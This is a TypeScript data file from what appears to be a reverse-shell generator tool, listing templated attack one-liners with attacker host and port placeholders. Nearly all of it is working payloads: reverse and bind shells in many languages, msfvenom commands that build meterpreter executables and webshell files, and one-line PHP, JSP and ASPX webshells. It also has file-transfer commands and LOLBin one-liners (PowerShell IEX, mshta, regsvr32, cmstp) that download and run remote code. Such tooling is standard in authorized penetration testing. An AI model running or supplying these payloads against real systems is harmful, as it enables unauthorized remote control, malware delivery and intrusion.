import { PayloadEntry } from "../../lib/api"

export type Platform = "linux" | "windows" | "any"
export type Group = "reverse" | "bind" | "listener" | "msfvenom" | "tty" | "web" | "transfer" | "lolbin"

export interface Payload {
  id: string
  group: Group
  label: string
  platform: Platform
  template: string
  encodable?: boolean
}

export const GROUPS: { id: Group; label: string }[] = [
  { id: "reverse", label: "Reverse shells" },
  { id: "bind", label: "Bind shells" },
  { id: "listener", label: "Listeners" },
  { id: "msfvenom", label: "msfvenom" },
  { id: "tty", label: "TTY upgrade" },
  { id: "web", label: "Webshells" },
  { id: "transfer", label: "File transfer" },
  { id: "lolbin", label: "LOLBins (download & run)" },
]

export const PAYLOADS: Payload[] = [
  {
    id: "rev-bash-i",
    group: "reverse",
    label: "Bash /dev/tcp",
    platform: "linux",
    template: "bash -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1", 
    encodable: true,
  },
  {
    id: "rev-bash-5555",
    group: "reverse",
    label: "Bash read line",
    platform: "linux",
    template: "exec 5<>/dev/tcp/{{lhost}}/{{lport}};cat <&5 | while read line; do $line 2>&5 >&5; done",
    encodable: true,
  },
  {
    id: "rev-sh-mkfifo",
    group: "reverse",
    label: "sh mkfifo",
    platform: "linux",
    template: "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {{lhost}} {{lport}} >/tmp/f",
    encodable: true,
  },
  {
    id: "rev-nc-e",
    group: "reverse",
    label: "nc -e",
    platform: "linux",
    template: "nc {{lhost}} {{lport}} -e /bin/sh",
    encodable: true,
  },
  {
    id: "rev-ncat-ssl",
    group: "reverse",
    label: "ncat ssl",
    platform: "any",
    template: "ncat --ssl {{lhost}} {{lport}} -e /bin/bash",
    encodable: true,
  },
  {
    id: "rev-python3",
    group: "reverse",
    label: "Python3",
    platform: "linux",
    template: "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{{lhost}}\",{{lport}}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"/bin/bash\")'",
    encodable: true,
  },
  {
    id: "rev-php",
    group: "reverse",
    label: "PHP",
    platform: "linux",
    template: "php -r '$sock=fsockopen(\"{{lhost}}\",{{lport}});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    encodable: true,
  },
  {
    id: "rev-perl",
    group: "reverse",
    label: "Perl",
    platform: "linux",
    template: "perl -e 'use Socket;$i=\"{{lhost}}\";$p={{lport}};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
    encodable: true,
  },
  {
    id: "rev-ruby",
    group: "reverse",
    label: "Ruby",
    platform: "linux",
    template: "ruby -rsocket -e'f=TCPSocket.open(\"{{lhost}}\",{{lport}}).fileno;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    encodable: true,
  },
  {
    id: "rev-powershell",
    group: "reverse",
    label: "PowerShell TCP",
    platform: "windows",
    template: "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{{lhost}}',{{lport}});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\"",
    encodable: true,
  },
  {
    id: "rev-powercat",
    group: "reverse",
    label: "powercat",
    platform: "windows",
    template: "powercat -c {{lhost}} -p {{lport}} -e powershell",
    encodable: true,
  },
  {
    id: "rev-socat",
    group: "reverse",
    label: "socat",
    platform: "linux",
    template: "socat TCP:{{lhost}}:{{lport}} EXEC:'bash -li',pty,stderr,setsid,sigint,sane",
    encodable: true,
  },
  {
    id: "bind-nc",
    group: "bind",
    label: "nc bind",
    platform: "linux",
    template: "nc -lvnp {{lport}} -e /bin/bash",
  },
  {
    id: "bind-socat",
    group: "bind",
    label: "socat bind",
    platform: "linux",
    template: "socat TCP-LISTEN:{{lport}},reuseaddr,fork EXEC:/bin/bash",
  },
  {
    id: "lst-nc",
    group: "listener",
    label: "nc listener",
    platform: "any",
    template: "nc -lvnp {{lport}}",
  },
  {
    id: "lst-rlwrap",
    group: "listener",
    label: "rlwrap nc",
    platform: "any",
    template: "rlwrap -cAr nc -lvnp {{lport}}",
  },
  {
    id: "lst-ncat-ssl",
    group: "listener",
    label: "ncat ssl listener",
    platform: "any",
    template: "ncat --ssl -lvnp {{lport}}",
  },
  {
    id: "lst-socat-tty",
    group: "listener",
    label: "socat full tty listener",
    platform: "any",
    template: "socat file:`tty`,raw,echo=0 TCP-LISTEN:{{lport}}",
  },
  {
    id: "lst-msf",
    group: "listener",
    label: "msfconsole handler",
    platform: "any",
    template: "msfconsole -q -x 'use multi/handler; set payload {{payload|default:linux/x64/shell_reverse_tcp}}; set LHOST {{lhost}}; set LPORT {{lport}}; run'",
  },
  {
    id: "mv-win-exe",
    group: "msfvenom",
    label: "Windows exe meterpreter",
    platform: "windows",
    template: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f exe -o shell.exe",
  },
  {
    id: "mv-win-exe-stageless",
    group: "msfvenom",
    label: "Windows exe stageless",
    platform: "windows",
    template: "msfvenom -p windows/x64/shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f exe -o shell.exe",
  },
  {
    id: "mv-linux-elf",
    group: "msfvenom",
    label: "Linux elf",
    platform: "linux",
    template: "msfvenom -p linux/x64/shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f elf -o shell.elf",
  },
  {
    id: "mv-php",
    group: "msfvenom",
    label: "PHP",
    platform: "any",
    template: "msfvenom -p php/reverse_php LHOST={{lhost}} LPORT={{lport}} -f raw -o shell.php",
  },
  {
    id: "mv-asp",
    group: "msfvenom",
    label: "ASPX",
    platform: "windows",
    template: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f aspx -o shell.aspx",
  },
  {
    id: "mv-war",
    group: "msfvenom",
    label: "WAR (Tomcat)",
    platform: "any",
    template: "msfvenom -p java/jsp_shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f war -o shell.war"
  },
  {
    id: "mv-psh",
    group: "msfvenom",
    label: "PowerShell",
    platform: "windows",
    template: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f psh -o shell.ps1",
  },
  {
    id: "tty-python",
    group: "tty",
    label: "Python pty spawn",
    platform: "linux",
    template: "# in reverse shell:\npython3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n# Ctrl+Z, then on kali:\nstty raw -echo; fg\n# then in shell:\nexport TERM=xterm; stty rows 38 columns 116",
  },
  {
    id: "tty-script",
    group: "tty",
    label: "script pty",
    platform: "linux",
    template: "script /dev/null -c bash",
  },
  {
    id: "rev-openssl",
    group: "reverse",
    label: "OpenSSL",
    platform: "linux",
    template: "rm -f /tmp/s; mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {{lhost}}:{{lport}} > /tmp/s; rm /tmp/s",
    encodable: true,
  },
  {
    id: "rev-awk",
    group: "reverse",
    label: "awk",
    platform: "linux",
    template: "awk 'BEGIN {s = \"/inet/tcp/0/{{lhost}}/{{lport}}\"; while(42) { do{ printf \"shell>\" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != \"exit\") close(s); }}' /dev/null",
    encodable: true,
  },
  {
    id: "rev-telnet",
    group: "reverse",
    label: "telnet mkfifo",
    platform: "linux",
    template: "TF=$(mktemp -u); mkfifo $TF && telnet {{lhost}} {{lport}} 0<$TF | /bin/sh 1>$TF",
    encodable: true,
  },
  {
    id: "rev-busybox",
    group: "reverse",
    label: "busybox nc",
    platform: "linux",
    template: "busybox nc {{lhost}} {{lport}} -e /bin/sh",
    encodable: true,
  },
  {
    id: "rev-bash-udp",
    group: "reverse",
    label: "Bash UDP",
    platform: "linux",
    template: "sh -i >& /dev/udp/{{lhost}}/{{lport}} 0>&1",
    encodable: true,
  },
  {
    id: "bind-python3",
    group: "bind",
    label: "Python3",
    platform: "any",
    template: "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind((\"0.0.0.0\",{{lport}}));s.listen(1);conn,addr=s.accept();os.dup2(conn.fileno(),0);os.dup2(conn.fileno(),1);os.dup2(conn.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    encodable: true,
  },
  {
    id: "bind-ncat",
    group: "bind",
    label: "ncat",
    platform: "linux",
    template: "ncat -l {{lport}} -e /bin/bash",
    encodable: true,
  },
  {
    id: "lst-openssl",
    group: "listener",
    label: "OpenSSL s_server",
    platform: "any",
    template: "openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes && openssl s_server -quiet -key key.pem -cert cert.pem -port {{lport}}",
  },
  {
    id: "lst-pwncat",
    group: "listener",
    label: "pwncat-cs",
    platform: "any",
    template: "pwncat-cs -lp {{lport}}",
  },
  {
    id: "mv-python",
    group: "msfvenom",
    label: "Python",
    platform: "any",
    template: "msfvenom -p python/meterpreter/reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f raw -o shell.py",
  },
  {
    id: "mv-jsp",
    group: "msfvenom",
    label: "JSP",
    platform: "any",
    template: "msfvenom -p java/jsp_shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f raw -o shell.jsp",
  },
  {
    id: "mv-dll",
    group: "msfvenom",
    label: "Windows DLL",
    platform: "windows",
    template: "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f dll -o shell.dll",
  },
  {
    id: "mv-macho",
    group: "msfvenom",
    label: "macOS macho",
    platform: "any",
    template: "msfvenom -p osx/x64/shell_reverse_tcp LHOST={{lhost}} LPORT={{lport}} -f macho -o shell.macho",
  },
  {
    id: "web-php",
    group: "web",
    label: "PHP",
    platform: "any",
    template: "<?php system($_GET['cmd']); ?>",
  },
  {
    id: "web-jsp",
    group: "web",
    label: "JSP",
    platform: "any",
    template: "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
  },
  {
    id: "web-aspx",
    group: "web",
    label: "ASPX",
    platform: "windows",
    template: "<%@ Page Language=\"C#\"%><% System.Diagnostics.Process.Start(\"cmd.exe\", \"/c \" + Request[\"cmd\"]); %>",
  },
  {
    id: "xfer-http-server",
    group: "transfer",
    label: "Python HTTP server",
    platform: "any",
    template: "python3 -m http.server {{lport}}",
  },
  {
    id: "xfer-smbserver",
    group: "transfer",
    label: "impacket smbserver",
    platform: "any",
    template: "impacket-smbserver share . -smb2support",
  },
  {
    id: "xfer-wget",
    group: "transfer",
    label: "wget",
    platform: "linux",
    template: "wget http://{{lhost}}:{{lport}}/FILE -O /tmp/FILE",
  },
  {
    id: "xfer-curl",
    group: "transfer",
    label: "curl",
    platform: "linux",
    template: "curl http://{{lhost}}:{{lport}}/FILE -o /tmp/FILE",
  },
  {
    id: "xfer-certutil",
    group: "transfer",
    label: "certutil",
    platform: "windows",
    template: "certutil -urlcache -split -f http://{{lhost}}:{{lport}}/FILE FILE",
  },
  {
    id: "xfer-pwsh",
    group: "transfer",
    label: "PowerShell download",
    platform: "windows",
    template: "powershell -c \"(New-Object Net.WebClient).DownloadFile('http://{{lhost}}:{{lport}}/FILE','FILE')\"",
  },
  {
    id: "lolbin-pwsh-iex",
    group: "lolbin",
    label: "PowerShell IEX (fileless)",
    platform: "windows",
    template: "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://{{lhost}}:{{lport}}/FILE.ps1')\"",
  },
  {
    id: "lolbin-pwsh-iwr",
    group: "lolbin",
    label: "PowerShell download & run",
    platform: "windows",
    template: "powershell -c \"iwr http://{{lhost}}:{{lport}}/FILE -o C:\\Windows\\Temp\\FILE; C:\\Windows\\Temp\\FILE\"",
  },
  {
    id: "lolbin-mshta",
    group: "lolbin",
    label: "mshta HTA",
    platform: "windows",
    template: "mshta http://{{lhost}}:{{lport}}/FILE.hta",
  },
  {
    id: "lolbin-regsvr32",
    group: "lolbin",
    label: "regsvr32 scriptlet",
    platform: "windows",
    template: "regsvr32 /s /n /u /i:http://{{lhost}}:{{lport}}/FILE.sct scrobj.dll",
  },
  {
    id: "lolbin-msiexec",
    group: "lolbin",
    label: "msiexec remote MSI",
    platform: "windows",
    template: "msiexec /q /i http://{{lhost}}:{{lport}}/FILE.msi",
  },
  {
    id: "lolbin-wmic-xsl",
    group: "lolbin",
    label: "wmic XSL",
    platform: "windows",
    template: "wmic os get /format:\"http://{{lhost}}:{{lport}}/FILE.xsl\"",
  },
  {
    id: "lolbin-bitsadmin",
    group: "lolbin",
    label: "bitsadmin download",
    platform: "windows",
    template: "bitsadmin /transfer j /download /priority foreground http://{{lhost}}:{{lport}}/FILE C:\\Windows\\Temp\\FILE",
  },
  {
    id: "lolbin-cmstp",
    group: "lolbin",
    label: "cmstp INF",
    platform: "windows",
    template: "cmstp /ni /s http://{{lhost}}:{{lport}}/FILE.inf",
  },
]

const VALID_PLATFORMS = ["linux", "windows", "any"] as const

export function packToPayload(e: PayloadEntry): Payload | null {
  const group = GROUPS.find((g) => g.id === e.group)?.id
  if (!group) return null
  const platform = VALID_PLATFORMS.find((p) => p === e.platform) ?? "any"
  return { id: e.id, group, label: e.label, platform, template: e.template, encodable: e.encodable }
}

export function mergePayloadPacks(entries: PayloadEntry[]): Payload[] {
  const extra = entries.map(packToPayload).filter((p): p is Payload => p !== null)
  const extraIds = new Set(extra.map((p) => p.id))
  return [...PAYLOADS.filter((p) => !extraIds.has(p.id)), ...extra]
}
